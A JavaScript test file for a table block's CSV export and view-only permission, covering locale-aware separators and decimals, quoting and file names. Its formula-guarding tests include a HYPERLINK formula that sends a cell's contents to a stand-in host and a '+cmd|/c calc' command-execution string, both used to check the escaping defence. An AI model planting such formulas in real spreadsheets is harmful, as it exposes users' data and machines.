// Table blocks: "Export CSV", and no editing for someone who may only view the document.
//
// Both asked for by a reader through the contact form (3.18.0). The CSV has to open in a French or
// German Excel as well as an English one, keep numbers as numbers, and never hand a spreadsheet a
// formula someone typed into a cell.

import { fileURLToPath, pathToFileURL } from 'node:url';
import { dirname, resolve as _resolve } from 'node:path';

const ROOT = _resolve(dirname(fileURLToPath(import.meta.url)), '..');
const R = (p) => pathToFileURL(_resolve(ROOT, p)).href;

let pass = 0, fail = 0;
const eq = (name, got, want) => {
  if (JSON.stringify(got) === JSON.stringify(want)) pass++;
  else { fail++; console.log(`  FAIL ${name}\n    got  ${JSON.stringify(got)}\n    want ${JSON.stringify(want)}`); }
};

globalThis.location = { search: '' };
const U = await import(R('src/util.js'));
const C = await import(R('src/render/table-csv.js'));
U.setLocale('en-US');

// ---- who may edit ----------------------------------------------------------------------------
eq('no flag: may edit', U.isViewer(), false);
globalThis.location = { search: '?access=full&readonly=false&culture=fr-FR' };
eq('readonly=false: may edit', U.isViewer(), false);
globalThis.location = { search: '?access=full&readonly=true' };
eq('readonly=true: view only', U.isViewer(), true);
globalThis.location = { search: '' };

// ---- one cell --------------------------------------------------------------------------------
const money = { type: 'Numeric', widgetOptions: { numMode: 'currency', currency: 'EUR' } };
const share = { type: 'Numeric', widgetOptions: { numMode: 'percent' } };
eq('currency: the number alone, no grouping', C.csvValue(1581, money), '1581');
eq('comma decimals', C.csvValue(1234.5, money, ','), '1234,5');
eq('negative stays a number', C.csvValue(-3.25, { type: 'Numeric' }, ','), '-3,25');
eq('percent keeps %', C.csvValue(0.2567, share), '25.67%');
eq('percent, comma', C.csvValue(0.2567, share, ','), '25,67%');
eq('int', C.csvValue(2026, { type: 'Int' }), '2026');
eq('numbers kept as text in the demo data', C.csvValue('12.5', { type: 'Numeric' }, ','), '12,5');
eq('text in a number column, as shown', C.csvValue('n/a', { type: 'Numeric' }), 'n/a');
eq('empty', C.csvValue(null, money), '');
eq('date', C.csvValue('2026-12-19', { type: 'Date' }, ','), '2026-12-19');
eq('yes/no', [C.csvValue(true, { type: 'Bool' }), C.csvValue(false, { type: 'Bool' })], ['Yes', 'No']);
eq('reference shows the label', C.csvValue(2, { type: 'Ref:People', refLabels: { 2: 'Ana Costa' } }), 'Ana Costa');
eq('choice list joined', C.csvValue(['L', 'Red', 'Blue'], { type: 'ChoiceList' }), 'Red, Blue');

// ---- formulas typed into a cell --------------------------------------------------------------
const text = { type: 'Text' };
eq('=formula is text', C.csvValue('=HYPERLINK("https://x.test/?d="&A1)', text), "'=HYPERLINK(\"https://x.test/?d=\"&A1)");
eq('@formula is text', C.csvValue('@SUM(A1:A9)', text), "'@SUM(A1:A9)");
eq('+formula is text', C.csvValue('+cmd|/c calc', text), "'+cmd|/c calc");
eq('phone number stays', C.csvValue('+33 6 12 34 56 78', text), '+33 6 12 34 56 78');
eq('minus number as text stays', C.csvValue('-5', text), '-5');
eq('minus word is guarded', C.csvValue('-A1', text), "'-A1");

// ---- the file --------------------------------------------------------------------------------
const cols = [{ id: 'Name', label: 'Name', type: 'Text' }, { id: 'Total', label: 'Total', ...money }];
const rows = [{ Name: 'Dupont; "Jean"', Total: 1234.5 }, { Name: ' padded', Total: 8 }];
eq('English: commas, point, BOM, CRLF', C.tableCsv(cols, rows, 'en-US'),
  '\uFEFFName,Total\r\n"Dupont; ""Jean""",1234.5\r\n" padded",8\r\n');
eq('French: semicolons and comma decimals', C.tableCsv(cols, rows, 'fr-FR'),
  '\uFEFFName;Total\r\n"Dupont; ""Jean""";1234,5\r\n" padded";8\r\n');
eq('German too', C.tableCsv(cols, [{ Name: 'a,b', Total: 2.5 }], 'de-DE'), '\uFEFFName;Total\r\na,b;2,5\r\n');
eq('line break inside a cell is quoted', C.tableCsv([cols[0]], [{ Name: 'a\nb' }], 'en-US'), '\uFEFFName\r\n"a\nb"\r\n');
eq('no rows: the header alone', C.tableCsv(cols, [], 'en-US'), '\uFEFFName,Total\r\n');
U.setLocale('fr-FR');
eq("the document's locale by default", C.tableCsv([cols[1]], [{ Total: 0.5 }]), '\uFEFFTotal\r\n0,5\r\n');
U.setLocale('en-US');

// ---- file name -------------------------------------------------------------------------------
eq('title as the name', C.csvName('Orders: 2026 / "open"'), 'Orders 2026 open.csv');
eq('no title', C.csvName(''), 'table.csv');

console.log(`${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
